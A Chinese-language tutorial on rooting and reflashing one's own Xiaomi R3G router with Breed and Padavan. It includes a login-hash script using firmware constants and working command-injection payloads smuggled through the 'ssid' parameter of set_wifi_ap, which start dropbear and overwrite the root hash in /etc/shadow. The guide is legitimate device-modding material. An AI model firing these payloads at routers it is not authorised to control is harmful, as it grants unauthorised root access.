# 小米路由器 R3G 刷 Breed + Padavan（免小米账号）

中文 | [English](/Xiaomi-R3G-flash-breed-padavan.en.md)

> 记录一次完整实践：**不绑定小米账号、不用官方“开启 SSH 工具”**，把一台全新小米路由器 3G（R3G）刷成 Breed + Padavan。
>
> 本文已脱敏：不含任何私钥、密码、MAC/SN 等个人信息。
>
> 适用对象：**你自己的设备**。刷机有风险，务必先备份。

---

## 0. 结果概览

| 项目 | 结果 |
|---|---|
| 路由器 | 小米路由器 3G（R3G），MT7621A + 256MB DDR3 + 128MB NAND（ESMT） |
| 最终固件 | hiboy Padavan `3.4.3.9-099`，构建于 **2024-05-31** |
| Bootloader | Breed `r1416 [2022-07-24] (git-46ae2a1)`，ver 1.2 |
| 最终 LAN | `192.168.123.1`（Padavan 默认网段） |
| Web 账号 | `admin` / `admin`（默认，登录后建议修改） |

核心思路：

```
原厂稳定版
  └─(网页升级接口刷入)─> 开发版 2.25.124
        └─(set_wifi_ap 的 ssid 命令注入)─> root shell
              └─(启动 dropbear + 设置密码)─> SSH
                    └─(mtd write)─> Breed
                          └─(Breed Web 上传)─> Padavan
```

> 关键点：官方教程要登录小米账号下载 `miwifi_ssh.bin`；这里改用**开发版固件自带的命令注入**直接拿 root，从而完全绕开账号。

---

## 1. 组件与版本清单

| 组件 | 版本 / 标识 | 说明 |
|---|---|---|
| 路由器型号 | 小米路由器 3G（R3G） | MT7621A，256MB DDR3，128MB NAND（ESMT） |
| 原厂稳定版 | `2.28.24` | 此版本**不存在**下文用到的注入点 |
| 开发版固件 | `2.25.124` | `miwifi_r3g_firmware_12f97_2.25.124.bin` |
| 开发版 MD5 | `c1501c245aca04018fd065284d012f97` | 与文件名中的 `12f97` 对应 |
| Breed | `r1416 [2022-07-24] (git-46ae2a1)`，ver 1.2 | NAND 版，512KB |
| Breed 镜像 MD5 | `606810cdd896da9bd80d7cb288ac0124` | 512KB Bootloader 分区镜像（含 0xFF 填充）；官方 `.bin` 文件更小，MD5 以发布页为准 |
| Padavan | hiboy `3.4.3.9-099`，2024-05-31 | `MI-R3G_3.4.3.9-099.trx` |
| Padavan MD5 | `01cd55fcc8c5cfcd718dd36941ea5295` | 大小 14,969,504 字节 |
| Padavan 内核 | `Linux 3.4.113 ... #2 SMP Fri May 31 06:39:22 CST 2024` | 与官方同批次构建一致 |

下载地址：

- 开发版（官方）：
  `http://bigota.miwifi.com/xiaoqiang/rom/r3g/miwifi_r3g_firmware_12f97_2.25.124.bin`
- Padavan 最新版：
  `https://opt.cn2qq.com/padavan/MI-R3G_3.4.3.9-099.trx`
- Padavan 旧版存档（按月份）：
  `https://opt.cn2qq.com/旧文件/padavan_<YY-MM-N>/MI-R3G_3.4.3.9-099.trx`
  本次用 `padavan_24-06-1/`（内核编译于 2024-05-31，打包于 2024-06-01 00:29 CST）。

---

## 2. 准备

- 一台电脑，一个 **USB 转网线**网卡。
- 网线接 R3G 的 **LAN 口**（不是 Internet/WAN 口）。
- 不需要 U 盘，不需要小米账号。

### 网卡设置

全程按“手动设静态 IP”的方式操作（不同系统命令不同，这里只写地址）：

| 阶段 | 电脑网卡 IP | 说明 |
|---|---|---|
| 原厂 / 开发版 | `192.168.31.2/24` | 路由器为 `192.168.31.1`；开发版不发 DHCP |
| Breed | `192.168.1.2/24` | Breed 为 `192.168.1.1`，不发 DHCP |
| Padavan | 自动获取（DHCP） | 路由器默认 `192.168.123.1` |

---

## 3. 确认型号与固件

路由器默认 `192.168.31.1`：

```bash
curl -s http://192.168.31.1/cgi-bin/luci/api/xqsystem/init_info
```

典型返回：

```json
{"romversion":"2.28.24","hardware":"R3G","inited":0,"id":"<SN>", ...}
```

- `hardware` 必须是 `R3G`；
- `id` 是设备的 SN。

> 全新机器 `inited:0`，网页会强制引导到“下载 App”。不用管，接口仍然可用。

---

## 4. 刷入开发版 2.25.124（走网页升级接口，不用 U 盘）

### 4.1 下载并校验

```bash
mkdir -p ./r3g && cd ./r3g
curl -L -o miwifi_r3g_dev_2.25.124.bin \
  "http://bigota.miwifi.com/xiaoqiang/rom/r3g/miwifi_r3g_firmware_12f97_2.25.124.bin"
md5 miwifi_r3g_dev_2.25.124.bin
# 期望：c1501c245aca04018fd065284d012f97
```

文件头应为小米固件魔数 `HDR1`：

```bash
xxd -l 16 miwifi_r3g_dev_2.25.124.bin
# 00000000: 4844 5231 ...   -> "HDR1"
```

### 4.2 登录拿 stok（初始化登录）

新机器 `inited:0`，可以用“初始化登录”直接拿到 stok，密码用默认 `admin`：

```python
import hashlib, time, random, urllib.request, urllib.parse

KEY = 'a2ffa5c9be07488bbb04a3a47d3c5f6a'   # 固件内置常量（公开的反编译结果）
MAC = '<电脑网卡的 MAC>'

nonce = "0_%s_%d_%d" % (MAC, int(time.time()), random.randint(0, 9999))
inner = hashlib.sha1(('admin' + KEY).encode()).hexdigest()
pwd   = hashlib.sha1((nonce + inner).encode()).hexdigest()

q = urllib.parse.urlencode(dict(username='admin', logtype=2,
                                password=pwd, nonce=nonce, init=1))
url = 'http://192.168.31.1/cgi-bin/luci/api/xqsystem/login?' + q
print(urllib.request.urlopen(url, timeout=8).read().decode())
# 返回 {"code":0,"token":"<stok>","url":".../;stok=<stok>/web/init/guide"}
```

拿到 `stok`。

### 4.3 上传固件

网页升级接口在 `/uploadfile` 前缀下：

```bash
S=<stok>
curl -F "image=@./r3g/miwifi_r3g_dev_2.25.124.bin;type=application/octet-stream" \
  "http://192.168.31.1/uploadfile/cgi-bin/luci/;stok=$S/api/xqsystem/upload_rom"
# 期望：{"code":0,"downgrade":true}
```

### 4.4 触发真正刷写

上传只是把包放好，真正写 NAND 的是 `flash_rom`：

```bash
curl "http://192.168.31.1/cgi-bin/luci/;stok=$S/api/xqsystem/flash_rom?custom=1&recovery=1"
# 期望：{"code":0}
```

> `recovery=1` 表示同时清除旧配置（降级推荐）。
>
> 之后路由器会擦写 NAND 并重启，约 1~3 分钟。**不要断电**。

### 4.5 验证

```bash
curl -s http://192.168.31.1/cgi-bin/luci/api/xqsystem/init_info
# romversion 应变成 2.25.124
```

> 开发版**不发 DHCP**，电脑需要手动设静态 IP `192.168.31.2/24`。

---

## 5. 初始化开发版（解锁完整 API）

开发版刚刷完是 `inited:0`，很多 API 会返回 403。先初始化：

### 5.1 初始化登录（同上，拿 stok）

```python
# 与 4.2 相同，init=1，密码默认 admin
```

### 5.2 调用 set_router_normal

需要计算 `nonce / oldPwd / newPwd`：

- `KEY = a2ffa5c9be07488bbb04a3a47d3c5f6a`
- `IV  = 64175472480004614961023454661220`
- `nonce = "0_<MAC>_<unix>_<rand>"`
- `inner = SHA1(oldPassword + KEY).hex`
- `oldPwd = SHA1(nonce + inner).hex`
- `newPwd = Base64( AES-128-CBC(key=inner[0:32], iv=IV, plaintext=SHA1(newPassword+KEY).hex) )`

```python
import hashlib, time, random, subprocess, base64, urllib.parse, urllib.request

KEY='a2ffa5c9be07488bbb04a3a47d3c5f6a'
IV ='64175472480004614961023454661220'
STOK='<stok>'
MAC='<电脑网卡的 MAC>'

nonce = "0_%s_%d_%d" % (MAC, int(time.time()), random.randint(0,9999))
inner = hashlib.sha1(('admin'+KEY).encode()).hexdigest()
oldPwd = hashlib.sha1((nonce+inner).encode()).hexdigest()
newPwd = base64.b64encode(subprocess.run(
    ['openssl','enc','-aes-128-cbc','-K',inner[:32],'-iv',IV,'-nosalt'],
    input=inner.encode(), capture_output=True).stdout).decode()

ssid = 'Xiaomi_R3G'
data = dict(name=ssid, locale='zh_cn', ssid=ssid, password='12345678',
            encryption='mixed-psk', nonce=nonce, newPwd=newPwd,
            oldPwd=oldPwd, txpwr=0)

url = 'http://192.168.31.1/cgi-bin/luci/;stok=%s/api/misystem/set_router_normal' % STOK
req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode(), method='POST')
print(urllib.request.urlopen(req, timeout=20).read().decode())
# 期望：{"workmode":0,"ip":"192.168.31.1","code":0}
```

之后 `init_info` 里 `inited` 会变成 `1`，完整 API 打开。

---

## 6. 命令注入拿 root

### 6.1 漏洞点

开发版 `2.25.124` 的：

```
GET /cgi-bin/luci/;stok=<stok>/api/xqnetwork/set_wifi_ap
```

参数 `ssid` 会被拼进 shell（实际命令为 `iwpriv wl0 set SiteSurvey="<ssid>"`，`wl1` 也会跑一次，所以命令执行 **两次**）。

验证方法（无害）：把 `ssid` 设为 `$(sleep 6)`，响应时间会从约 4.7s 变成约 16.8s：

```bash
S=<stok>
B="http://192.168.31.1/cgi-bin/luci/;stok=$S/api/xqnetwork/set_wifi_ap"
curl -s -o /dev/null -w '%{time_total}s\n' -G "$B" \
  --data-urlencode 'ssid=$(sleep 6)' \
  --data 'password=12345678&encryption=WPA2PSK'
```

> 注意：原厂稳定版 `2.28.24` 也暴露了 `set_wifi_ap`，但**已修复**，同样的 `$(sleep 6)` 不会执行。必须在开发版 `2.25.124` 上做。

### 6.2 启动 dropbear

```bash
P='$(nvram set ssh_en=1; nvram commit; /etc/init.d/dropbear start)'
curl -s -o /dev/null -G "$B" \
  --data-urlencode "ssid=$P" \
  --data 'password=12345678&encryption=WPA2PSK'
```

之后 22 端口会打开：

```bash
nc -z 192.168.31.1 22 && echo open
```

### 6.3 设置 root 密码

`/root` 是只读 squashfs，但 `/etc` 是可写 ubifs。直接改 `/etc/shadow`：

```bash
HASH=$(openssl passwd -1 -salt r3g '你的密码')
P="\$(sed -i 's#^root:[^:]*:#root:$HASH:#' /etc/shadow; /etc/init.d/dropbear restart)"
curl -s -o /dev/null -G "$B" \
  --data-urlencode "ssid=$P" \
  --data 'password=12345678&encryption=WPA2PSK'
```

---

## 7. SSH 登录

老版本 dropbear 只支持旧算法，现代 OpenSSH 需要显式打开：

```bash
sshpass -p '你的密码' ssh -T \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o KexAlgorithms=+diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 \
  -o HostKeyAlgorithms=+ssh-rsa,ssh-dss \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  root@192.168.31.1 'id'
# uid=0(root) gid=0(root)
```

> 也可以不用 `sshpass`，用：
> ```bash
> printf '#!/bin/sh\necho "你的密码"\n' > /tmp/askpass.sh && chmod +x /tmp/askpass.sh
> SSH_ASKPASS=/tmp/askpass.sh SSH_ASKPASS_REQUIRE=force ssh -T ...
> ```
> `ssh -T` 的 stdout 是二进制安全的，适合下面备份分区。

---

## 8. 备份原厂分区（非常重要）

开发版分区表（`cat /proc/mtd`）：

| 分区 | 大小 | 说明 |
|---|---|---|
| `mtd0` ALL | 0x07F80000 | 整片 NAND（约 127MB） |
| `mtd1` Bootloader | 0x80000 | 原厂 u-boot |
| `mtd2` Config | 0x40000 | |
| `mtd3` Bdata | 0x40000 | MAC/SN 等 |
| `mtd4` Factory | 0x40000 | 无线校准 |
| `mtd5/6/7` | 0x40000 | crash / crash_syslog / reserved0 |
| `mtd8..14` | | kernel/rootfs/overlay/ubi 等 |

备份：

```bash
rsh(){ sshpass -p '你的密码' ssh -T -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o KexAlgorithms=+diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 \
  -o HostKeyAlgorithms=+ssh-rsa,ssh-dss \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  root@192.168.31.1 "$@"; }

mkdir -p ./r3g/backup_new
rsh 'dd if=/dev/mtd1 2>/dev/null' > ./r3g/backup_new/Bootloader.bin
rsh 'dd if=/dev/mtd2 2>/dev/null' > ./r3g/backup_new/Config.bin
rsh 'dd if=/dev/mtd3 2>/dev/null' > ./r3g/backup_new/Bdata.bin
rsh 'dd if=/dev/mtd4 2>/dev/null' > ./r3g/backup_new/Factory.bin
rsh 'dd if=/dev/mtd0 2>/dev/null' > ./r3g/backup_new/ALL.bin
```

校验大小：Bootloader 524288、其余小分区 262144、ALL 133693440。

> 踩坑：开发版上 `wget --post-file` 不支持、`nc` 也不通，最终用 `ssh -T` 的二进制 stdout 备份最稳。

---

## 9. 获取 Breed

Breed 是通用的 Bootloader，官方发布页：

```
https://breed.hackpascal.net/breed-mt7621-xiaomi-r3g.bin
```

部分网络无法直连，可用可信镜像。务必确认是 **R3G 的 NAND 版**，不要用 R3、SPI 版。

拿到文件后校验：

```bash
ls -l breed_r3g.bin          # 524288
md5 breed_r3g.bin            # 512KB 分区镜像：606810cdd896da9bd80d7cb288ac0124
dd if=breed_r3g.bin bs=1 count=64 2>/dev/null | strings | grep -i breed
# Breed MT7621 / Copyright (C) 2022 HackPascal
```

> 若下载的是官方 `.bin` 文件，其 MD5 以发布页为准（本仓库 README 记录为 `e65d...`）；512KB 分区镜像因含 0xFF 填充，MD5 不同。

确认文件里没有夹带别的设备的 MAC/配置：

```python
import re
d = open('breed_r3g.bin','rb').read()
i = len(d)-1
while i >= 0 and d[i] == 0xFF:
    i -= 1
print('代码区约', i+1, '字节，其余为 0xFF 填充')
print('MAC 数量:', len(re.findall(rb'[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}', d)))
```

---

## 10. 写入 Breed

```bash
rsh 'cat > /tmp/breed.bin' < breed_r3g.bin
rsh 'md5sum /tmp/breed.bin'          # 必须与本地一致
rsh 'mtd write /tmp/breed.bin Bootloader; echo exit=$?'
rsh 'dd if=/dev/mtd1 2>/dev/null | md5sum'   # 回读必须一致
```

> 开发版布局里 `Bootloader` 是 `mtd1`（0x0，512KB）。
> 写入后原厂 u-boot 被替换，系统将无法再启动，只能进 Breed——这是预期行为。

重启：

```bash
rsh 'sync; reboot'
```

---

## 11. 进入 Breed

1. 路由器断电；
2. **按住 reset 不放**，通电；
3. 等指示灯**开始闪烁**（约 5~10 秒），松开 reset；
4. 电脑网卡设静态 IP `192.168.1.2/24`（Breed 不发 DHCP）；
5. 浏览器 / curl 访问 **`http://192.168.1.1`**，标题应为 **“Breed Web 恢复控制台”**。

本次 Breed 信息：

```
Breed r1416 [2022-07-24] (git-46ae2a1), ver 1.2
CPU: MediaTek MT7621A
DRAM: 256MB DDR3
Flash: ESMT NAND 128MB
Model: 小米路由器 3G
```

> Breed 空闲一段时间后会尝试引导固件；没有固件就会退出网页。重新进入就再“按住 reset + 通电”。

---

## 12. 刷 Padavan（Breed Web 接口）

### 12.1 下载与校验

```bash
cd ./r3g
curl -L -o MI-R3G_3.4.3.9-099_24-06-1.trx \
  "https://opt.cn2qq.com/旧文件/padavan_24-06-1/MI-R3G_3.4.3.9-099.trx"
md5 MI-R3G_3.4.3.9-099_24-06-1.trx
# 01cd55fcc8c5cfcd718dd36941ea5295（与同目录 MD5.txt 一致）
```

确认内核版本：

```python
import lzma, struct, re
d = open('MI-R3G_3.4.3.9-099_24-06-1.trx','rb').read()
ksize = struct.unpack('>I', d[12:16])[0]
k = lzma.decompress(d[64:64+ksize], format=lzma.FORMAT_ALONE)
print(re.search(rb'Linux version[^\x00]{0,120}', k).group(0).decode())
# Linux version 3.4.113 ... #2 SMP Fri May 31 06:39:22 CST 2024
```

### 12.2 上传到 Breed

先看 Breed 的可用布局：`http://192.168.1.1/api/upgrade.json`，其中有
`xiaomi_r3g_padavan`（“小米 R3G Padavan”），对应字段名 `fw`。

上传（multipart）：

```bash
curl -F "submit=Upload" \
     -F "fw_type=generic" \
     -F "flash_layout=xiaomi_r3g_padavan" \
     -F "fw_file=@./r3g/MI-R3G_3.4.3.9-099_24-06-1.trx;type=application/octet-stream" \
     "http://192.168.1.1/upload.html"
```

返回确认页，里面有一个 `magic`，例如：

```html
<button onclick="location='/upgrading.html?magic=642544157'">更新</button>
```

先核对文件信息（可选）：

```bash
curl "http://192.168.1.1/api/upload.json?magic=<magic>"
# {"type":"generic","files":[{"name":"固件","size":"14.28MB",
#   "md5":"01cd55fcc8c5cfcd718dd36941ea5295","fsp":"小米 R3G Padavan"}]}
```

### 12.3 触发写入

```bash
curl "http://192.168.1.1/upgrading.html?magic=<magic>"
```

轮询进度：

```bash
curl "http://192.168.1.1/api/upgrade_state.json?magic=<magic>"
# {"progress":100,"action":"done"}
```

### 12.4 重启

Breed 的重启页 `/reboot.html` 里有一个 `magic`：

```bash
# 从 /reboot.html 取 magic，然后：
curl -X POST -F "submit=Reboot" -F "magic=<reboot_magic>" \
  "http://192.168.1.1/rebooting.html"
```

> 不带 `magic` 的请求只会 302，不会真正重启。

---

## 13. 完成后的默认信息

- LAN：**`192.168.123.1`**（该 Padavan 构建的默认网段）
- Web：`http://192.168.123.1`，账号 `admin` / `admin`
- DHCP 正常，电脑会拿到 `192.168.123.x`
- 默认 SSH 关闭，可在「系统管理 → 服务」里开启

> 该默认网段与常见的 `192.168.31.1` 不同，接入时按实际网段访问。

---

## 14. 踩坑与注意事项

1. **稳定版没有这个注入**：`2.28.24` 的 `set_wifi_ap` 不执行 `$()`，必须先刷开发版 `2.25.124`。
2. **`/locale`、`set_config_iotdev` 不存在**：这版固件没有，别照搬网上其他型号的 PoC。
3. **开发版不发 DHCP**：刷完要手动设静态 IP，否则电脑一直是 `169.254.x`。
4. **网页刷开发版要两步**：`upload_rom` 只是上传，`flash_rom?custom=1` 才真正写 NAND。
5. **Breed 的上传/重启都要 `magic`**：`/upload.html` 上传后拿 `magic` 再访问 `/upgrading.html?magic=...`；重启同理。
6. **Breed 空闲会退出网页**：没固件时它会尝试引导，网页就没了；按住 reset 重新进。
7. **`/root` 只读**：公钥放 `/root/.ssh` 会失败；要么改 `/etc/passwd` 的 home，要么直接改 `/etc/shadow` 设密码。
8. **老 dropbear 算法**：SSH 需加 `KexAlgorithms=+diffie-hellman-group14-sha1`、`HostKeyAlgorithms=+ssh-rsa,ssh-dss`。
9. **备份优先**：至少备份 `Bootloader`、`Factory`、`Bdata`、`Config`；有空间再备份 `ALL`。
10. **供电稳定**：擦写 NAND 期间绝不能断电。

---

## 15. 文件清单（示例，`./r3g/`）

```
miwifi_r3g_dev_2.25.124.bin              开发版固件（MD5 c1501c...）
breed_r3g.bin                            Breed 512KB（MD5 606810...）
MI-R3G_3.4.3.9-099_24-06-1.trx           Padavan（MD5 01cd55...）
backup_new/
  ALL.bin                                整片 NAND（133,693,440 字节）
  Bootloader.bin                         原厂 u-boot（524288）
  Config.bin                             262144
  Bdata.bin                              262144
  Factory.bin                            262144
```

---

## 附录 A：关键参数速查

```
登录/加密
  KEY = a2ffa5c9be07488bbb04a3a47d3c5f6a   # 固件内置常量（公开）
  IV  = 64175472480004614961023454661220   # 固件内置常量（公开）
  nonce = "0_<MAC>_<unix>_<0..9999>"
  oldPwd = SHA1(nonce + SHA1(password + KEY).hex).hex
  newPwd = Base64(AES-128-CBC(SHA1(password+KEY).hex[0:32], IV, SHA1(newpassword+KEY).hex))

开发版接口
  GET  /cgi-bin/luci/api/xqsystem/login?...&init=1
  POST /api/misystem/set_router_normal
  GET  /api/xqnetwork/set_wifi_ap?ssid=...        # 注入点
  GET  /api/xqsystem/upload_rom                   # 前缀 /uploadfile
  GET  /api/xqsystem/flash_rom?custom=1&recovery=1

Breed 接口
  POST /upload.html        fields: submit=Upload, fw_type=generic,
                                 flash_layout=xiaomi_r3g_padavan, fw_file=@...
  GET  /upgrading.html?magic=<magic>
  GET  /api/upgrade_state.json?magic=<magic>
  POST /rebooting.html     fields: submit=Reboot, magic=<magic>

分区
  开发版: Bootloader=mtd1 (0x0, 512KB)
  Padavan: Bootloader=mtd0 (0x0, 512KB)
```

## 附录 B：恢复原厂

如果以后要恢复原厂固件：

- 在 Breed 里选 **“固件更新 → 编程器固件”**，上传备份的 `ALL.bin`（或对应的完整编程器固件）；
- 或用原厂 U 盘刷机法刷回官方 ROM。

> 恢复前务必确认备份完整、型号一致。

---

## 风险声明

本文仅用于**你自己的设备**。刷机、写 Bootloader 都有变砖风险；不同硬件版本、不同固件版本的行为可能不同。请先备份，量力而行。
